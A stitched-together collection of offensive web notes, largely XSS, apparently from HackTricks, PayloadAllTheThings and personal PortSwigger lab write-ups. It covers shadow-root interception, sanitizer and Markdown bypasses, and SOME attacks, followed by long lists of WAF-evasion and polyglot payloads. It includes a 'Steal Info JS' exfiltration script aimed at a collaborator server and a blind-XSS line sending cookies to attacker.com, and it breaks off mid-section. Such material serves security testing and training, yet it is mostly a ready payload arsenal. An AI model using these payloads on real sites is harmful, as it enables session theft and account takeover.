(() => { const orig = Element.prototype.attachShadow; window.__shadowRoots = []; Element.prototype.attachShadow = function (init) { const root = orig.call(this, init); window.__shadowRoots.push({ host: this, mode: init.mode, root }); return root; }; })();
```

This is one of the most important takeaways when auditing apps or browser extensions that wrongly assume `closed` protects secrets, CSRF tokens, anti-clickjacking UI, or privileged controls.

> Source: HackTricks

---

## Practice

A good lab for this topic is the DiceCTF `shadow` challenge, which chained DOM XSS with closed-shadow-root abuse and CSS-based extraction ideas.

> Source: HackTricks

---

## Sanitizer and mXSS footguns

Recent sanitizer bypasses made DSD more relevant for XSS research: - If a sanitizer parses attacker HTML into a DOM tree and returns **live DOM** (for example `DocumentFragment`) instead of a string, a hidden DSD subtree may survive the cleanup step. - Returning a string is often safer here because `innerHTML` serialization does **not** include shadow roots. - Allowing `<template>` without recursively sanitizing its contents, or allowing the `shadowrootmode` attribute, can convert apparently inert markup into executable DOM. - Template handling is also a good place to look for **mutation XSS** bugs when sanitized markup is later re-parsed in a different context. Typical risky pattern:

```javascript
const frag = sanitize(userHTML, { returnDOM: true }); target.appendChild(frag);
```

If `frag` still contains a declarative shadow root, the append operation can reintroduce attacker-controlled handlers inside the page.

> Source: HackTricks

---

## Why attackers care

- `mode: "closed"` only hides the root from `element.shadowRoot`; code running in the same JS realm can still intercept its creation. - DSD allows HTML such as `<template shadowrootmode="open">...</template>` to create real shadow roots during parsing. - Newer sinks such as `Element.setHTMLUnsafe()` and `ShadowRoot.setHTMLUnsafe()` can materialize DSD from attacker-controlled HTML. - Some sanitizers still treat `<template>`/DSD as inert markup and become bypassable when they return **live DOM** instead of a serialized string.

> Source: HackTricks

---

## Leak Content by Treating It as an ICO Image

In a related challenge, a crafted prefix makes the response parse as an ICO image and positions one secret byte in the image-width field. Loading successive variants as cross-origin images and reading their `width` reveals the secret one byte at a time.

> Source: HackTricks

---

## Leak Script Content by Interpreting It as UTF-16

If a `text/plain` response lacks the `X-Content-Type-Options: nosniff` header, a browser may accept it as a script. In the cited challenge, an attacker-controlled prefix supplies a UTF-16 byte-order mark and valid JavaScript bytes. The remaining secret is then decoded as valid identifier characters, allowing the script to expose it through a property of `window`.

> Source: HackTricks

---

## Same Origin Method Execution

Sometimes an application provides only constrained JavaScript execution, such as control of a callback identifier that the server inserts into a script response. If that execution occurs in a page with a useful DOM, it may invoke sensitive methods or click controls. The vulnerable callback endpoint itself, however, is often a minimal document with no valuable UI. SOME bridges that gap: the constrained script runs in a same-origin auxiliary window and uses its `window.opener` reference to reach a more interesting document in the opener. Basically, the attack flow is the following: - Find a **callback that you can abuse** (potentially limited to \[\w\\.\_]). - If it is not limited and arbitrary JavaScript is possible, treat it as ordinary XSS. - Make the **victim open a page** controlled by the **attacker** - The **page will open itself** in a **different window** (the new window will have the object **`opener`** referencing the initial one) - The **initial page** will load the **page** where the **interesting DOM** is located. - The **second page** will load the **vulnerable page abusing the callback** and using the **`opener`** object to **access and execute some action in the …

> Source: HackTricks

---

## Same Origin Method Execution — Example

- The SOME Playground provides a deliberately vulnerable example. - In this example the server generates JavaScript from the callback parameter: `<script>opener.{callback_content}</script>`. That is why the callback itself does not need to repeat `opener`. - Also check this CTF writeup: [https://ctftime.org/writeup/36068](https://ctftime.org/writeup/36068)

> Source: HackTricks

---

## Same Origin Method Execution — Exploitation

- Use the SOME Generator to build a PoC for this attack class. - Use the targeting tool to derive a clickable element's DOM method path.

> Source: HackTricks

---

## Steal Info JS

```javascript // SELECT HERE THE EXFILTRATION MODE (more than 1 can be selected) // If any GET method is selected (like location or RQ_GET), it's recommended to exfiltrate each info 1 by 1 var ATTACKER_SERVER = "https://weecosb5a2k7jc0cwlyksg9qzh57tw.burpcollaborator.net" var EXFIL_BY_IMG = false var EXFIL_BY_RQ_GET = false var EXFIL_BY_RQ_POST = true var EXFIL_BY_FETCH_GET = false var EXFIL_BY_FETCH_POST = false var EXFIL_BY_NAV = false var EXFIL_BY_LOC = false var ALL_INFO = "" // Only used by Location exfiltration // Function to make the data possible to transmit via either GET or POST function encode(text) { return encodeURI(btoa(text)) } // Functions to exfiltrate the information function exfil_info(info_name, text, is_final = false) { if (EXFIL_BY_IMG) exfil_by_img(info_name, text) if (EXFIL_BY_RQ_GET) exfil_by_rq_get(info_name, text) if (EXFIL_BY_RQ_POST) exfil_by_rq_post(info_name, text) if (EXFIL_BY_FETCH_GET) exfil_by_fetch_get(info_name, text) if (EXFIL_BY_FETCH_POST) exfil_by_fetch_post(info_name, text) if (EXFIL_BY_NAV) exfil_by_nav(info_name, text) if (EXFIL_BY_LOC) { if (is_final) exfil_by_loc(info_name, text) else ALL_INFO += "\n\n" + info_name + "=" + text } } …
```

> Source: HackTricks

---

## XSS in Markdown

If attacker-controlled Markdown is rendered as HTML, test whether the parser and sanitizer combination allows XSS. Behavior varies by implementation and configuration; CommonMark permits raw HTML unless the application disables or sanitizes it.

> Source: HackTricks

---

## HTML tags

The most direct case is raw HTML accepted by the Markdown parser and passed to the browser without appropriate sanitization.

```html
<script> alert(1) </script> <img src="x" onerror="alert(1)" />
```

You can find more examples in the [main XSS page of hacktricks](README.md).

> Source: HackTricks

---

## Base-URL rewriting

A filter can reject event handlers and dangerous URL schemes yet still allow document-wide metadata. If raw HTML survives, test whether an injected `<base>` changes how later relative resources are resolved. A 2025 Nuxt MDC issue demonstrated this parser-policy gap: validation covered ordinary `href`/`src` properties but failed to reject the `base` element, allowing a relative script URL to be redirected to an attacker origin.

```html
<base href="https://attacker.example/"> <script src="/xss.js"></script>
```

The chain requires a subsequent relative resource that the renderer allows and CSP does not block. Also watch browser traffic after rendering: lazy-loaded scripts, styles, and images may resolve only after the Markdown has already altered the document base URL.

> Source: HackTricks

---

## Gopher

Some server-side Markdown renderers fetch linked resources. If a renderer supports `gopher://`, this can become an SSRF primitive capable of sending crafted bytes to internal services; browser-only Markdown rendering does not provide this behavior.

```

```

> Source: HackTricks

---

## HTML Sanitiser Markdown Bypass

The following code **sanitises the attacker-controlled Markdown source before parsing it**. This order is unsafe: the Markdown parser runs after the security boundary and can create executable HTML that DOMPurify never inspected.

```html
<script src="https://cdn.jsdelivr.net/npm/dompurify@2.3.6/dist/purify.min.js"></script> <script src="https://cdn.jsdelivr.net/npm/marked@4.0.14/lib/marked.umd.min.js"></script> <script> const qs = new URLSearchParams(location.search) if (qs.get("content")?.length > 0) { document.body.innerHTML = marked.parse( DOMPurify.sanitize(qs.get("content")) ) } </script>
```

Payload examples:

```html
<a title="a <img src=x onerror=alert(1)>" >yep</a > ------------------------------------------------ [x](y '<style> ')<img src=1 onerror=alert(1)>"> ---------------------------------------------- [ ](#"> ) ---------------------------------------------- ` ">
```

> Source: HackTricks

---

## Test the final DOM: mutation XSS

Treat Markdown rendering as a chain of interpreters: **Markdown/extensions → HTML → sanitizer → serialization → browser sink**. Capture every intermediate representation and inspect the live DOM after insertion. A sanitizer can approve one tree, while browser error recovery creates a different tree after serialization and reparsing (mXSS). High-value probes mix malformed markup with HTML/SVG/MathML namespace transitions, raw-text elements, and very deep nesting; checking the sanitized string for `onerror` is not enough.

```html
<svg><style><a id="</style><img src=x onerror=alert(1)>"></svg> <math><mtext><table><mglyph><style><img src=x onerror=alert(1)>
```

Use these as **pipeline regression shapes**, not universal payloads: the result depends on the Markdown engine, enabled extensions, sanitizer version/configuration, DOM implementation, and final sink. In a real browser, compare `renderer(markdown)`, `sanitizer(renderedHTML)`, and `sink.innerHTML`; then enumerate element namespaces, event-handler attributes, and resolved `href`/`src` properties in the final DOM.

> Source: HackTricks

---

## Xss

<img src=https://google.com/file.png onerror=alert("onerror")> <script>alert("Hi!")</script> <script>alert(document.cookie)</script> <script>alert(document.domain)</script> <script>alert(document.location)</script> <svg onload=alert("onload")> <svg onload=alert`onload`> <img src=https://store-images.s-microsoft.com/image/apps.20300.13703813498146682.59ea0965-457f-440d-a02e-2a8fce6ff46e.404b0156-857f-463c-87b0-49dafb530f9e onmouseover=alert("onmouseover!!")> #Inside a paragraph <html> Mahmoud Ali </html> ABCDE" in Articles No results for "ABCDEF" in Articles ==$0

---

## <!-- This is a comment and won't be shown or executed on the website>

… so it reflects like:- <h1>0 search results for 'Mahmoud'</h1><!--'</h1> or:- Mahmoud'</h1><svg onload=alert()><!-- so it reflects like:- <h1>0 search results for 'Mahmoud'</h1><svg onload=alert()><!--'</h1> #Stored XSS into HTML context with nothing encoded comment: This is my comment name: Nate Lawliet website: https://website.com source code:- This is my comment Payload with comment:- comment: This is my comment<svg onload=alert()><!-- Source code: This is my comment<svg onload=alert()><!-- #Reflected XSS into a JavaScript string with angle brackets HTML encoded searchbox: Nate source code:- <script> var searchTerms = 'Nate'; document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">'); </script> payload:- Nate'; alert("Well done");// UI XSS:- in upload picture (.jpg .png .ico .svg) >> we will focus on .svg which is responsible for icons on websites. svg XSS payloads > online > save as .svg image upload image > afte that > open image in a new tab > it should execute XSS also if you find this file: https://example.com/swagger-ui >> google swagger ui XSS not necessarily swagger-ui > explore other options as well.

---

## <!-- This is a comment and won't be shown or executed on the website>

… edDomain, movieplayer, xmlPath, eventhandler, callback (more on OWASP page) XSS can be found in:- parameters inputs contact us pages headers inside images, pdf and files cookies paths and directories --->portwigger<--- -> Reflected XSS into HTML context with nothing encoded This lab contains a simple reflected cross-site scripting vulnerability in the search functionality. after searching and from source code: <h1>0 search results for 'hello'</h1> payload: hello'</h1><svg onload=alert("hi")><!-- <h1>0 search results for 'hello'</h1><svg onload=alert("hi")><!--'</h1> https://web-security-academy.net/?search=hello%27%3C%2Fh1%3E%3Csvg+onload%3Dalert%28%22hi%22%29%3E%3C%21-- -> Stored XSS into HTML context with nothing encoded This lab contains a stored cross-site scripting vulnerability in the comment functionality.

---

## <!-- This is a comment and won't be shown or executed on the website>

-> Stored XSS into HTML context with nothing encoded This lab contains a stored cross-site scripting vulnerability in the comment functionality. after leaving comment: This is a comment payload: <svg onload=alert("XSS")> <svg onload=alert("XSS")> -> DOM XSS in document.write sink using source location.search This lab contains a DOM-based cross-site scripting vulnerability in the search query tracking functionality. It uses the JavaScript document.write function, which writes data out to the page. The document.write function is called with data from location.search, which you can control using the website URL. after searching for ABCD: <h1>0 search results for 'ABCD'</h1> payload: ABCD"</h1><svg onload=alert("xss")> # ABCD' didn't work so we tried "ABCD and worked -> DOM XSS in innerHTML sink using source location.search This lab contains a DOM-based cross-site scripting vulnerability in the search blog functionality. It uses an innerHTML assignment, which changes the HTML contents of a div element, using data from location.search.

---

## <!-- This is a comment and won't be shown or executed on the website>

… a DOM-based cross-site scripting vulnerability in the search blog functionality. It uses an innerHTML assignment, which changes the HTML contents of a div element, using data from location.search. After searching for Hello >> no output in the source code. I tried Hello and it worked cuz using innerHTML to insert content, the browser parses the HTML structure. <img src=RANDOM onerror=alert("Hi")> <svg onload=alert("Hi")> -> DOM XSS in jQuery anchor href attribute sink using location.search source This lab contains a DOM-based cross-site scripting vulnerability in the submit feedback page. It uses the jQuery library's $ selector function to find an anchor element, and changes its href attribute using data from location.search. To solve this lab, make the "back" link alert document.cookie.

---

## <!-- This is a comment and won't be shown or executed on the website>

… jQuery library's $ selector function to find an anchor element, and changes its href attribute using data from location.search. To solve this lab, make the "back" link alert document.cookie. so when we inspect the back button we have an href points to "/" <a id="backLink" href="/">Back</a> so we basically remove / and inject a javascript code: <a href="javascript:alert(document.cookie)">Back</a> <a href="javascript:alert('xss')">Back</a> <a href="javascript:confirm('xss')">Back</a> -> DOM XSS in jQuery selector sink using a hashchange event This lab contains a vulnerability on the home page. It uses jQuery's $() selector function to auto-scroll to a given post, whose title is passed via the location.hash property. This works by taking one of the main topic names in the home page and it auto scrolls to it when we do: https://web-security-academy.net/#The Reverse Bucket List #this is the hashchange event and how to trigger

---

## <!-- This is a comment and won't be shown or executed on the website>

… taking one of the main topic names in the home page and it auto scrolls to it when we do: https://web-security-academy.net/#The Reverse Bucket List #this is the hashchange event and how to trigger So we can use something like: https://web-security-academy.net/#<img src=1 onerror=print()> it will trigger print page for a printer but this can't work when we send it to the victim for example as the whole payload url can't trigger the hashchangeevent when it's loaded, but the url has to load first then followed by the payload after #. so we nee to find a way to deliver the URL then inject the payload. So we need to craft a link with a customized body to send to the victim like this: <iframe src="https://YOUR-LAB-ID.web-security-academy.net/#" onload="this.src += '<img src=x onerror=print()>'" hidden="hidden"></iframe>

---

## <!-- This is a comment and won't be shown or executed on the website>

… ink with a customized body to send to the victim like this: <iframe src="https://YOUR-LAB-ID.web-security-academy.net/#" onload="this.src += '<img src=x onerror=print()>'" hidden="hidden"></iframe> This is the part of inspect to locate the hashchangeevent: inspeact > SHIFT CTRL F to search > search for <script: <script> $(window).on('hashchange', function(){ var post = $('section.blog-list h2:contains(' + decodeURIComponent(window.location.hash.slice(1)) + ')'); if (post) post.get(0).scrollIntoView(); }); </script> -> Reflected XSS into attribute with angle brackets HTML-encoded This lab contains a vulnerability in the search blog functionality where angle brackets are HTML-encoded. To solve this lab, perform a cross-site scripting attack that injects an attribute and calls the alert function. <input type=text placeholder='Search the blog...' name=search value="ABCD"> if we notice placeholder uses singlequote and value uses double quote, so if we wanna create a new attribite, it has to have single or double. so first we break out of the value by adding " and then create a new onclick or onmouseover attribute with double or single quotes

---

## <!-- This is a comment and won't be shown or executed on the website>

… wanna create a new attribite, it has to have single or double. so first we break out of the value by adding " and then create a new onclick or onmouseover attribute with double or single quotes " onclick="alert() # value="" onclick="alert()" " onclick="alert()"" # value="" onclick="alert()" "" " onclick='alert()' " # value="" onclick='alert()' "" - Stored XSS into anchor href attribute with double quotes HTML-encoded in the website input I put: website.com and it reflected in the source code: <a id="author" href="website.com">name</a> so I put in: javascript:alert("xss") and it triggers an alert when someone clicks on the hyperlink. <a id="author" href="javascript:alert(&quot;xss&quot;)">name</a>

---

## Xss

… ert(1)" '">><meter onmouseover="alert(1)"" <iframe/onload='this["src"]="javas&Tab;cript:al"+"ert``"';> <img/src=q onerror='new Function`al\ert\`1\``'> $.get('http://sakurity.com/jqueryxss') >> try encoding with octal, unicode, hex, base64 a polyglot payload JavaScript://%250A/*?'/*\'/*"/*\"/*`/*\`/*%26apos;)/*<! →</Title/</Style/</Script/</textArea/</iFrame/</noScript>\74k<K/contentEditable/autoFocus/OnFocus=/*${/*/;{/**/(import(/https:\\X55.is?1=14564/.source))}//\76 → XSS with iframe <iframe src="https://www.bugbountytraining.com/challenges/challenge-6.php?url=javascript:name" name="<svg/onload=alert(90)>"> </iframe> to bypass cloudflare: <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 500 500"> <script>//<![CDATA[ alert(document.domain) //]]> </script> </svg> <svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"></svg> some reasons XSS happens: • DOM Manipulation: Browsers render HTML and execute JavaScript as instructed. Injected scripts manipulate the DOM, allowing execution. • Event Handlers: HTML elements with event handlers (like onclick, onload) can execute injected JavaScript if user input is included without validation. • Script Execution …

---

## Xss

… ected JavaScript if user input is included without validation. • Script Execution Context: Browsers execute scripts in the context of the page. Injected scripts can access cookies and sensitive data. • Lack of Output Encoding: User input inserted into HTML without encoding leads browsers to interpret it as executable code instead of plain text. • Document Referrer: Attackers may leverage document.referrer to target specific pages for injection. • HTTP Response Handling: Including user input in HTTP responses (headers or body) without sanitization can lead to reflected XSS. • JavaScript Execution Context: Dynamic functions constructed using eval() or similar methods can execute arbitrary code if user input is passed unsanitized. • Misconfigured Web Applications: Misconfigurations can allow scripts to be executed in unexpected ways, such as weak Content Security Policies. • Use of eval() and setTimeout(): Older applications often used these functions to execute user input as code, leading to vulnerabilities. • Insecure Frameworks: Some web frameworks may have vulnerabilities that fail to properly escape user-generated content. • Browser Extensions: Poorly designed extensions can …

---

## Xss

… tensions can inject scripts into web pages, inadvertently exposing users to XSS. • Reflected XSS in URL Parameters: Manipulated URLs can trigger JavaScript execution when victims click crafted links. • Stored XSS in User Profiles: Injected scripts in user profiles can execute when others view the profile, leading to data theft. • Email Injection: Including user-generated content in emails without sanitization can lead to XSS when recipients open the email. • Legacy Applications: Older applications may contain hardcoded vulnerabilities due to outdated security practices. • Open Redirects: Vulnerabilities that allow redirection to malicious sites can exploit XSS through manipulated query strings. • Insecure File Uploads: Allowing file uploads without strict validation can lead to execution of malicious scripts when accessed. *Multi-context, filter bypass based polyglot payload #1 (Rsnake XSS Cheat Sheet) ';alert(String.fromCharCode(88,83,83))//';alert(String. fromCharCode(88,83,83))//";alert(String.fromCharCode (88,83,83))//";alert(String.fromCharCode(88,83,83))//-- ></SCRIPT>">'><SCRIPT>alert(String.fromCharCode(88,83,83)) </SCRIPT>

---

## Xss

… ,83))//';alert(String. fromCharCode(88,83,83))//";alert(String.fromCharCode (88,83,83))//";alert(String.fromCharCode(88,83,83))//-- ></SCRIPT>">'><SCRIPT>alert(String.fromCharCode(88,83,83)) </SCRIPT> Multi-context, filter bypass based polyglot payload #2 (Ashar Javed XSS Research) ">><marquee><img src=x onerror=confirm(1)></marquee>" ></plaintext\></|\><plaintext/onmouseover=prompt(1) ><script>prompt(1)</script>@gmail.com<isindex formaction=javascript:alert(/XSS/) type=submit>'-->" ></script><script>alert(1)</script>"><img/id="confirm&lpar; 1)"/alt="/"src="/"onerror=eval(id&%23x29;>'"><img src="http: //i.imgur.com/P8mL8.jpg"> Did you know <a ping="url1 url2 url3 ..."> is a thing?

---

## Xss

/script><script>alert(1)</script>"><img/id="confirm&lpar; 1)"/alt="/"src="/"onerror=eval(id&%23x29;>'"><img src="http: //i.imgur.com/P8mL8.jpg"> Did you know <a ping="url1 url2 url3 ..."> is a thing? javascript:alert(document.cookie) \u006A\u0061\u0076\u0061\u0073\u0063\u0072\u0069\u0070\u0074\u003A\u0061\u006C\u0065\u0072\u0074\u0028\u0064\u006F\u0063\u0075\u006D\u0065\u006E\u0074\u002E\u0063\u006F\u006F\u006B\u0069\u0065\u0029 javascript:alert("Hi, This is an XSS vulnerability!!!") \u006A\u0061\u0076\u0061\u0073\u0063\u0072\u0069\u0070\u0074\u003A\u0061\u006C\u0065\u0072\u0074\u0028\u0022\u0048\u0069\u002C\u0020\u0054\u0068\u0069\u0073\u0020\u0069\u0073\u0020\u0061\u006E\u0020\u0058\u0053\u0053\u0020\u0076\u0075\u006C\u006E\u0065\u0072\u0061\u0062\u0069\u006C\u0069\u0074\u0079\u0021\u0021\u0021\u0022\u0029 javascript:alert(document.domain) \u006A\u0061\u0076\u0061\u0073\u0063\u0072\u0069\u0070\u0074\u003A\u0061\u006C\u0065\u0072\u0074\u0028\u0064\u006F\u0063\u0075\u006D\u0065\u006E\u0074\u002E\u0064\u006F\u006D\u0061\u0069\u006E\u0029 javascript:alert(document.location) …

---

## Xss

61\u0076\u0061\u0073\u0063\u0072\u0069\u0070\u0074\u003A\u0061\u006C\u0065\u0072\u0074\u0028\u0064\u006F\u0063\u0075\u006D\u0065\u006E\u0074\u002E\u006C\u006F\u0063\u0061\u0074\u0069\u006F\u006E\u0029 <img ="=" title="><img src=1 onerror=alert(1)>" <<img src=x onerror='prompt(1)'< #BugBountyTip When you are dealing with XSS try to change the device or user-agent to Mobile you might get it work, in my case the homepage is different in devices the XSS is in username and the payload is Unicode UTF-16 XSS vector without >, \, 'alert', parentheses, quotes and spaces <svg/onload=t=/aler/.source+/t/.source;window.onerror=window[t];throw+1;// thank you @brutelogic ...WAF Bypass: "><brute+onbeforescriptexecute=a=alert,a(1%26%23x29> #security #XSS #KNOXSS onffocusofocuscfocusufocuss="prompt(1)" - useful when waf replaces things like 'focus' to null, leaving us with onfocus="prompt(1)" - https://twitter.com/zseano/status/837160885181243392 ?x=<script%20src=data:&x=alert(1);> One that should bypass some XSS filters, by @dsopas <meter onmouseover="alert(1)" Uppercase #XSS <SVG ONLOAD=&#97&#108&#101&#114&#116(1)> …

---

## Xss

26%23108%26%23101%26%23114%26%23116%281%29%3E XSS bypass for a weak filter - riyaz walikar <img src=x onerror="[]['constructor']['constructor']('ale'+'rt(0)')()"> var of "Function ('ale'+'rt(0)')()" <svg> <a xml:base="javascript:alert(1)//" href="#"><circle r="100" /> </svg> //Firefox :) .- https://twitter.com/kinugawamasato/status/898950198826721280 #XSS Tip Smiling face with sunglasses I guess this one could solve all your HTMLi problems (regular, inline & JS block) '"</Script><Html Onmouseover=(alert)(1) // - https://twitter.com/brutelogic/status/903987636448219136 This might lead to some fun XSS on status-code errors: header("HTTP/1.0 999 <img src=x onerror=alert(1)>"); - https://twitter.com/fransrosen/status/912795907313356800 SomeTime It's Work! #XSS #Payload <sVg/oNloAd="JaVaScRiPt:/**\/*\'/"\eval(atob('Y29uZmlybShkb2N1bWVudC5kb21haW4pOw=='))"> <iframe src=jaVaScrIpT:eval(atob('Y29uZmlybShkb2N1bWVudC5kb21haW4pOw=='))> "><svg/onload=alert(1)> <img>/><svg/onload=alert(1)> "></\/\</script><script>alert(1)</script> "><script>alert("xss");</script> Hello :) ^ [My favorite one - works like 80% of the time for me]. </style><script>a=eval;b=alert;a(b(/XSS/.source));</script> That's …

---

## Xss

… t('XSS');">Hello :) ^ [My favorite one - works like 80% of the time for me]. </style><script>a=eval;b=alert;a(b(/XSS/.source));</script> That's all for now that I'll share. Enjoy the payloads too. ;) x@x.com<--`<img/src=` onerror=alert("Friendly-XSS")> --!> or <--`<img/src=` onerror=alert("Friendly-XSS")> --!> https://twitter.com/DaherMohamed4/status/1277009961688719360 To test XSS + SQLi + SSTI/CSTI with the same payload use : '"><svg/onload=prompt(5);> ' ==> for Sql injection "><svg/onload=prompt(5);> ==> for XSS ==> for SSTI/CSTI <noscript><img src=x onerror=alert(1)>"> CSP Bypass, script-src 'self' data: <script ?/src="data:+,\u0061lert%281%29">/</script> When you find input field which allows " (quotes), try this payload: "autofocus onfocus=alert(1)// -> Doesn't work "type%3d"text"autofocus%20onfocus%3d"alert(1)" -> Works Finally found my first bug on @synack ..I am just loving it. Bug: XSS through file upload. Payload: */alert(1)</script><script>/* https://twitter.com/ManasH4rsh/status/1358742847789232128?s=20 There is so much to learn about HTML and JS hacks from this code: <svg/onload=throw/**/Uncaught=window.onerror=eval,&quot;;alert\501\51&quot;> This is inspired by …

---

## Xss

… this code: <svg/onload=throw/**/Uncaught=window.onerror=eval,&quot;;alert\501\51&quot;> This is inspired by @garethheyes and will execute an 'alert(1)' without using parentheses, spaces or quotes! The Best XSS Polyglot! Police cars revolving lightPolice cars revolving light jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e </stYle/</titLe/</teXtarEa/</scRipt/--!><h1>aa</h1>\x3csVg/<sVg/oNloAd=alert()//>\x3e </a><a href=https://www.google.com>Test</a> \"><<img onerror=alert(49609) src> "><<img onerror=alert(49609) src> https://github.com/TheKingOfDuck/easyXssPayload/blob/master/burpXssPayload.txt HTML INJECTION + XSS INJECTION Heavy check mark //<h1>_Y000!_ //<marquee>_Y000!_</marquee> //<marquee onstart=alert`_Y000!_`>_Y000!_</marquee> Url/?color= Payloas "><svg/onload=alert(document.domain)>" Url/?language= Payload %22%3E%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E Url/?redirect_url= Payload javascript:alert() Without ">" (XSS) <svg onload='alert(1)' <svg onload="alert(1)" <svg onload=alert(1)// <svg onload=alert(1)+ <svg onload=alert(1)<!-- <opening_tag>PAYLOAD</closing_tag>

---

## Xss

… onload=alert%26%230000000040"1")> <svg onx=() onload=window.alert?.()> XSS payload to keep on your notes: <script>alert(1)</script> -> nginx block "><img src=x onerror=alert(1)> -> Wordfence block ax6zt%2522%253e%253cscript%253ealert%2528document.domain%2529%253c%252fscript%253ey6uu6 -> successful execution "Onx=() AutOfOcUs OnfOCuS=prompt(document.cookie)> Bypass Cloudflare payload #bugbountytips #infosec #bugbounty Bypass Cloudflare XSS payload "><img%20src=x%20onmouseover=prompt%26%2300000000000000000040;document.cookie%26%2300000000000000000041; #Cloudflare block alert() ,prompt(), confirm()? Just use another function to trigger #XSS lol Smiling face with open mouth and cold sweat Payload: document.write(atob(`PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==`));

---

## Xss

… re block alert() ,prompt(), confirm()? Just use another function to trigger #XSS lol Smiling face with open mouth and cold sweat Payload: document.write(atob(`PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==`)); bypassing basic filters <scr<script>ipt>alert(1)</scr<script>ipt> attribute injection "><img src=x onerror=alert(1)> url encoding bypass %3Cscript%3Ealert%281%29%3C%2Fscript%3E double encoding %253Cscript%253Ealert(1)%253C/script%253E html entity encoding bypass <img src=x onerror=alert(1)> null byte injection <script>alert(1)\x00</script> event handler injection "><svg/onload=alert(1)> bypassing content security policy <img src=x onerror=alert('XSS')> exploiting json responses {"username":"<script>alert(1)</script>"} dom based xss #<img src=x onerror=alert(1)> blind xss <script>new Image().src="http://attacker.com?cookie="+document.cookie;</script> xml injection for xss <![CDATA[<script>alert(1)</script>]]> javascript bypass "><img/src/onerror=alert(1)> using the eval() function ";alert(1);// angular template injection contextual xss testing attribute injection: "><input type="image" src="x" onerror="alert(1)"> url context: javascript:alert(1)// waf evasion techniques …

---

## Xss

… ert(1)"></object> <img src="x" onerror="alert(1)"/> <bgsound src="javascript:alert(1)"> <svg><script>alert(1)</script></svg> "><script>alert(1)</script> <script src="/path/to/your/script.js"></script> <select><noembed></select><script x='a@b'a> y='a@b'//a@b%0a\u0061lert('1')</script x> <svg onload=alert&#0000000040document.cookie)> <svg/oNLY%3d1/**/On+ONLoaD%3dco\u006efirm%26%23x28%3b%26%23x29%3b> <Svg Only=1 OnLoad=confirm(atob("Q2xvdWRmbGFyZSBCeXBhc3NLZCA6KQ=="))> <svg onload=alert&#0000000040document.cookie)> <svg/oNLY%3d1/**/On+ONLoaD%3dco\u006efirm%26%23x28%3b%26%23x29%3b> <Svg Only=1 OnLoad=confirm(atob("Q2xvdWRmbGFyZSBCeXBhc3NLZCA6KQ=="))> 6'%22()%26%25%22%3E%3Csvg/onload=prompt(1)%3E/ ;window/*aabb*/['al'%2b'ert'](document./*aabb*/Location); ">%0D%0A%0D%0A<x '="foo"><x foo='><img src=x onerror=javascript:alert(cloudfrontbypass)//> <svg onload='new Function*["Y000!"].find(al\u0065rt)*'> <svg onload="{hello:window . name instanceof{[Symbol.hasInstance]:eval}}"> <a href="j&Tab;a&Tab;v&Tab;a&Tab;s&Tab;c&Tab;r&Tab;i&Tab;p&Tab;t:console.log(1337)">XSS</a> <svg onload=prompt%26%230000000040document.cookie)> 6'%22()%26%25%22%3E%3Csvg/onload=prompt(1)%3E/ …

---

## Functions-

… alert confirm prompt <svg onload=alert(onload)> <svg onload=prompt(onload)> <svg onload=confirm(onload)>

---

## Bypass ";" using Another Character

```javascript
'te' * alert('*') * 'xt'; 'te' / alert('/') / 'xt'; 'te' % alert('%') % 'xt'; 'te' - alert('-') - 'xt'; 'te' + alert('+') + 'xt'; 'te' ^ alert('^') ^ 'xt'; 'te' > alert('>') > 'xt'; 'te' < alert('<') < 'xt'; 'te' == alert('==') == 'xt'; 'te' & alert('&') & 'xt'; 'te' , alert(',') , 'xt'; 'te' | alert('|') | 'xt'; 'te' ? alert('ifelsesh') : 'xt'; 'te' in alert('in') in 'xt'; 'te' instanceof alert('instanceof') instanceof 'xt';
```

> Source: PayloadAllTheThings

---

## Bypass "<" and ">" using ＜ and ＞

Use Unicode characters `U+FF1C` and `U+FF1E`, refer to [Bypass using Unicode](#bypass-using-unicode) for more.

```javascript
＜script/src=//evil.site/poc.js＞
```

> Source: PayloadAllTheThings

---

## Bypass Case Sensitive

To bypass a case-sensitive XSS filter, you can try mixing uppercase and lowercase letters within the tags or function names.

```javascript
<sCrIpt>alert(1)</ScRipt> <ScrIPt>alert(1)</ScRipT>
```

Since many XSS filters only recognize exact lowercase or uppercase patterns, this can sometimes evade detection by tricking simple case-sensitive filters.

> Source: PayloadAllTheThings

---

## Bypass Parenthesis and Semi Colon

- From @garethheyes

```javascript
<script>onerror=alert;throw 1337</script> <script>{onerror=alert}throw 1337</script> <script>throw onerror=alert,'some string',123,'haha'</script>
```

- From @terjanq

```js
<script>throw/a/,Uncaught=1,g=alert,a=URL+0,onerror=eval,/1/g+a[12]+[1337]+a[13]</script>
```

- From @cgvwzq

```js
<script>TypeError.prototype.name ='=/',0[onerror=eval]['/-alert(1)//']</script>
```

> Source: PayloadAllTheThings

---

## Bypass Quotes in Mousedown Event

You can bypass a single quote with &#39; in an on mousedown event handler

```javascript
<a href="" onmousedown="var name = '&#39;;alert(1)//'; alert('smthg')">Link</a>
```

> Source: PayloadAllTheThings

---

## Bypass Space Filter

- Bypass space filter with "/"

```javascript
<img/src='1'/onerror=alert(0)>
```

- Bypass space filter with `0x0c/^L` or `0x0d/^M` or `0x0a/^J` or `0x09/^I`

```html
<svg onload = alert(1) >
```

```ps1
$ echo "<svg^Lonload^L=^Lalert(1)^L>" | xxd 00000000: 3c73 7667 0c6f 6e6c 6f61 640c 3d0c 616c <svg.onload.=.al 00000010: 6572 7428 3129 0c3e 0a ert(1).>.
```

> Source: PayloadAllTheThings

---

## Bypass Word Blacklist with Code Evaluation

```javascript eval('ale'+'rt(0)'); Function("ale"+"rt(1)")(); new Function`al\ert\`6\``; setTimeout('ale'+'rt(2)'); setInterval('ale'+'rt(10)'); Set.constructor('ale'+'rt(13)')(); Set.constructor`al\x65rt\x2814\x29```; ```
```

> Source: PayloadAllTheThings

---

## Bypass document.cookie Blacklist

This is another way to access cookies on Chrome, Edge, and Opera. Replace COOKIE NAME with the cookie you are after. You may also investigate the getAll() method if that suits your requirements.

```js
